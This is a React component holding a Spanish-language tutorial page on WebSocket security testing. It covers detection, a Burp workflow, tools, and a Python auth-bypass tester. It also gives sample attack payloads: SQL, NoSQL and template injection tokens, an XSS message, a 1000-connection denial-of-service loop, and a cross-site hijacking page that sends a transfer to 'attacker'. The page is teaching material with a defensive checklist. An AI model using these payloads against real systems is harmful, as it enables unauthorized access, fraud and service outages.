// frontend/src/components/Hackademy/pages/WebSocketsSecurity.jsx
import React, { useState } from 'react';
import './pages.css';

const WebSocketsSecurity = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Web &gt; WebSockets
        </div>
        <h1 className="tutorial-title">WebSockets Security Testing</h1>
        <p className="tutorial-subtitle">
          Vulnerabilidades y técnicas de testing para aplicaciones WebSocket en tiempo real
        </p>
        <div className="tutorial-meta">
          <span>🕒 15 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ Web Security, Real-time Apps, API Testing, WebSocket Pentesting</span>
        </div>
      </header>

      <main className="tutorial-content">
        
        <div className="note-box">
          <strong>⚡ WebSockets:</strong> 
          Protocolo de comunicación full-duplex sobre TCP que permite comunicación bidireccional en tiempo real.
          Esencial en aplicaciones modernas como chats, trading en vivo, juegos multiplayer y dashboards.
        </div>

        <h2>Identificación de WebSockets</h2>

        <div className="code-block">
          <div className="code-header">
            <span>Métodos de detección</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('# Navegador: DevTools Network → WS\n# Burp: Proxy → WebSockets history\n# grep -r "new WebSocket" app/', 'code1')}
            >
              {copied === 'code1' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. NAVEGADOR (Chrome/Firefox)
F12 → Network → Filtrar "WS" o "WebSocket"
# Analizar mensajes enviados/recibidos
# Ver handshake HTTP inicial

# 2. BURP SUITE
Proxy → WebSockets history
# Configurar interceptación:
Proxy → Options → Intercept WebSocket messages ✅

# 3. ANÁLISIS DE CÓDIGO
grep -r "new WebSocket\|ws://\|wss://" /ruta/app/
# Buscar en JavaScript del cliente

# 4. ESCANEO AUTOMATIZADO
# Con Nuclei templates:
nuclei -u https://target.com -t websocket-templates/

# 5. TRÁFICO DE RED
tcpdump -i any -s 0 -A 'tcp port 80 or 443' | grep -i "upgrade.*websocket"
# Buscar headers específicos`}
          </code></pre>
        </div>

        <h2>Vulnerabilidades Comunes en WebSockets</h2>

        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Vulnerabilidad</th>
                <th>Descripción</th>
                <th>Impacto</th>
                <th>Prueba Recomendada</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong>Bypass de Autenticación</strong></td>
                <td>Conectar sin token o con tokens débiles</td>
                <td>Crítico</td>
                <td>Intentar conexión sin auth</td>
              </tr>
              <tr>
                <td><strong>Inyección en Mensajes</strong></td>
                <td>XSS, SQLi, SSTI a través de mensajes</td>
                <td>Alto</td>
                <td>Fuzzing de payloads en campos</td>
              </tr>
              <tr>
                <td><strong>Denegación de Servicio</strong></td>
                <td>Múltiples conexiones o mensajes grandes</td>
                <td>Alto</td>
                <td>Script para conexiones múltiples</td>
              </tr>
              <tr>
                <td><strong>Filtración de Información</strong></td>
                <td>Datos sensibles sin cifrar</td>
                <td>Medio</td>
                <td>Analizar tráfico WebSocket</td>
              </tr>
              <tr>
                <td><strong>CSWSH</strong></td>
                <td>Cross-Site WebSocket Hijacking</td>
                <td>Alto</td>
                <td>Probar sin validación de Origin</td>
              </tr>
              <tr>
                <td><strong>Ataques de Replay</strong></td>
                <td>Reutilización de mensajes</td>
                <td>Medio</td>
                <td>Reenviar mensajes capturados</td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>Testing con Burp Suite - Workflow Completo</h2>

        <div className="code-block">
          <div className="code-header">
            <span>Metodología Burp para WebSockets</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('# 1. Configurar interceptación\n# 2. Capturar handshake\n# 3. Modificar mensajes\n# 4. Fuzzing con Intruder', 'code2')}
            >
              {copied === 'code2' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
<pre><code>
{`## PASO 1: CONFIGURACIÓN INICIAL
Burp → Proxy → Options
Scroll a "Intercept WebSocket Messages"
Marcar ✅ "Intercept WebSocket messages"

## PASO 2: CAPTURAR HANDSHAKE
# El handshake inicial es HTTP normal:
GET /ws HTTP/1.1
Host: target.com
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Key: [random-key]
Origin: https://target.com

## PASO 3: ANÁLISIS EN REPEATER
1. WebSockets history → Right-click → Send to Repeater
2. Repeater → New WebSocket tab
3. Analizar estructura de mensajes

## PASO 4: MODIFICACIÓN DE MENSAJES
Mensaje original:
{"type":"auth","token":"jwt_token_here"}

Modificaciones a probar:
1. Token vacío/nulo:
{"type":"auth","token":""}

2. Token eliminado:
{"type":"auth"}

3. SQL Injection:
{"type":"auth","token":"' OR '1'='1"}

4. NoSQL Injection:
{"type":"auth","token":{"$ne":""}}

5. SSTI:
{"type":"auth","token":"{{7*7}}"}

## PASO 5: FUZZING CON INTRUDER
Configurar posición:
{"action":"§login§","data":"test"}

Payloads recomendados:
- Listas de SQLi/XSS
- Comandos OS
- Números, null, strings vacíos`}
</code></pre>
        </div>

        <h2>Herramientas Esenciales</h2>

        <div className="code-block">
          <div className="code-header">
            <span>Kit de herramientas WebSocket</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('npm install -g wscat\npip install websocket-client\n# wscat -c wss://target.com', 'code3')}
            >
              {copied === 'code3' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
<pre><code>
{`# 1. WSCAT (CLI Node.js)
npm install -g wscat
# Conexión básica:
wscat -c wss://target.com/ws
# Con headers:
wscat -c wss://target.com/ws -H "Authorization: Bearer token"

# 2. WEBSOCKET-CLIENT (Python)
pip install websocket-client
# Script básico:
import websocket
ws = websocket.WebSocket()
ws.connect("wss://target.com")
ws.send('{"test":"data"}')
print(ws.recv())

# 3. WEBSOCAT (Rust)
# Muy potente, actúa como cliente/servidor
websocat wss://target.com
echo '{"msg":"test"}' | websocat wss://target.com

# 4. EXTENSIONES DE NAVEGADOR
- Simple WebSocket Client (Chrome)
- WebSocket King (Chrome)

# 5. HERRAMIENTAS PENTESTING
- Burp Suite (WebSockets history)
- OWASP ZAP (soporte nativo)
- Mitmproxy (interceptación)`}
</code></pre>
        </div>

        <h2>Script de Testing Automatizado</h2>

        <div className="code-block">
          <div className="code-header">
            <span>Python tester para WebSockets</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('import websocket\nws = websocket.WebSocket()\nws.connect("wss://target.com")\nws.send(\'{"test":"data"}\')', 'code4')}
            >
              {copied === 'code4' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
<pre><code>
{`#!/usr/bin/env python3
"""
WebSocket Security Tester - Script básico
"""

import websocket
import json
import time

def test_websocket(url, auth_data=None):
    """Test básico de conexión WebSocket"""
    try:
        ws = websocket.WebSocket()
        ws.connect(url)
        
        print(f"[+] Conexión exitosa a {url}")
        
        # Si hay datos de autenticación
        if auth_data:
            ws.send(json.dumps(auth_data))
            response = ws.recv()
            print(f"[+] Respuesta auth: {response[:100]}")
        
        # Probar mensaje básico
        test_msg = {"action": "ping", "data": "test"}
        ws.send(json.dumps(test_msg))
        
        try:
            response = ws.recv()
            print(f"[+] Respuesta: {response[:200]}")
        except:
            print("[!] Timeout en respuesta")
        
        ws.close()
        return True
        
    except Exception as e:
        print(f"[!] Error: {e}")
        return False

def test_auth_bypass(url, auth_message):
    """Probar bypass de autenticación"""
    test_cases = [
        ("Sin token", {}),
        ("Token vacío", {"token": ""}),
        ("SQLi", {"token": "' OR '1'='1"}),
        ("NoSQLi", {"token": {"$ne": ""}}),
    ]
    
    for name, payload in test_cases:
        try:
            ws = websocket.WebSocket()
            ws.connect(url)
            
            # Combinar mensaje base con payload
            message = auth_message.copy()
            message.update(payload)
            
            ws.send(json.dumps(message))
            
            # Esperar respuesta breve
            ws.settimeout(2)
            response = ws.recv()
            
            if "error" not in response.lower() and "denied" not in response.lower():
                print(f"[!] POSIBLE BYPASS: {name}")
                print(f"    Respuesta: {response[:100]}")
            else:
                print(f"[+] Protegido: {name}")
                
            ws.close()
            
        except Exception as e:
            print(f"[!] Error en test {name}: {e}")

# Uso del script
if __name__ == "__main__":
    URL = "wss://target.com/ws"
    
    # Test conexión básica
    test_websocket(URL)
    
    # Test bypass auth
    auth_msg = {"type": "login", "username": "test", "token": "dummy"}
    test_auth_bypass(URL, auth_msg)`}
</code></pre>
        </div>

        <h2>Casos Comunes de Explotación</h2>

        <div className="code-block">
          <div className="code-header">
            <span>Ejemplos reales de vulnerabilidades</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('# 1. Bypass auth en chat\n# 2. XSS via WebSocket\n# 3. DoS con múltiples conexiones', 'code5')}
            >
              {copied === 'code5' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
<pre><code>
{`## CASO 1: BYPASS DE AUTENTICACIÓN
# Servidor validaba token solo al conectar, no en mensajes
# Explotación:
1. Conectar como usuario normal
2. Enviar mensaje modificado:
{"action":"admin_command","user":"admin"}
3. Servidor procesaba como admin

## CASO 2: XSS A TRAVÉS DE WEBSOCKET
# Aplicación mostraba mensajes sin sanitizar
# Explotación:
Enviar mensaje con XSS:
{"type":"chat","msg":"<img src=x onerror=alert(1)>"}
# Otros usuarios ejecutaban el script

## CASO 3: DENEGACIÓN DE SERVICIO
# Sin rate limiting en conexiones
# Explotación:
Script para múltiples conexiones:
for i in {1..1000}; do
    wscat -c wss://target.com/ws &
done
# Servidor se quedaba sin recursos

## CASO 4: CSWSH (Cross-Site WebSocket Hijacking)
# No validación de header Origin
# Explotación:
Página maliciosa con:
<script>
    ws = new WebSocket('wss://target.com/ws');
    ws.onopen = () => {
        ws.send(JSON.stringify({
            action: 'transfer',
            amount: 1000,
            to: 'attacker'
        }));
    };
</script>
# Usa cookies de víctima automáticamente`}
</code></pre>
        </div>

        <h2>Checklist de Seguridad</h2>

        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Check</th>
                <th>Descripción</th>
                <th>Importancia</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong>Validar Origin</strong></td>
                <td>Verificar header Origin en handshake</td>
                <td>Alta</td>
              </tr>
              <tr>
                <td><strong>Autenticación continua</strong></td>
                <td>Validar token en cada mensaje</td>
                <td>Crítica</td>
              </tr>
              <tr>
                <td><strong>Sanitizar input</strong></td>
                <td>Validar y sanitizar todos los campos</td>
                <td>Alta</td>
              </tr>
              <tr>
                <td><strong>Rate limiting</strong></td>
                <td>Límites por IP y conexión</td>
                <td>Alta</td>
              </tr>
              <tr>
                <td><strong>Usar WSS</strong></td>
                <td>Siempre WebSocket Secure (TLS)</td>
                <td>Crítica</td>
              </tr>
              <tr>
                <td><strong>Timeout config</strong></td>
                <td>Cerrar conexiones inactivas</td>
                <td>Media</td>
              </tr>
              <tr>
                <td><strong>Message size limits</strong></td>
                <td>Límite de tamaño de mensajes</td>
                <td>Media</td>
              </tr>
              <tr>
                <td><strong>Error handling</strong></td>
                <td>Errores genéricos sin info sensible</td>
                <td>Media</td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>Laboratorios de Práctica</h2>

        <div className="tip-box">
          <strong>🎯 LABS RECOMENDADOS:</strong>
          <ul>
            <li><strong>PortSwigger Web Security Academy:</strong> Labs de WebSocket incluidos</li>
            <li><strong>OWASP Juice Shop:</strong> Desafíos con WebSockets</li>
            <li><strong>TryHackMe:</strong> Rooms específicos para WebSocket</li>
            <li><strong>Crear lab propio:</strong> Node.js + Express + ws</li>
          </ul>
        </div>

        <div className="note-box">
          <strong>🔐 MEJORES PRÁCTICAS:</strong>
          <ul>
            <li><strong>Validar siempre:</strong> Origin, tokens, input</li>
            <li><strong>Monitorear:</strong> Alertar por comportamiento anómalo</li>
            <li><strong>Testing regular:</strong> Pentesting específico periódico</li>
            <li><strong>Educar equipo:</strong> Riesgos específicos de WebSockets</li>
            <li><strong>Defensa en profundidad:</strong> Múltiples capas de seguridad</li>
          </ul>
        </div>

      </main>

      <footer className="tutorial-navigation">
        <a href="/hackademy/powershell-exploitation" className="nav-button prev">
          ← Explotación con PowerShell
        </a>
        <a href="/hackademy/ctf-strategies" className="nav-button next">
          Estrategias CTF →
        </a>
      </footer>
    </div>
  );
};

export default WebSocketsSecurity;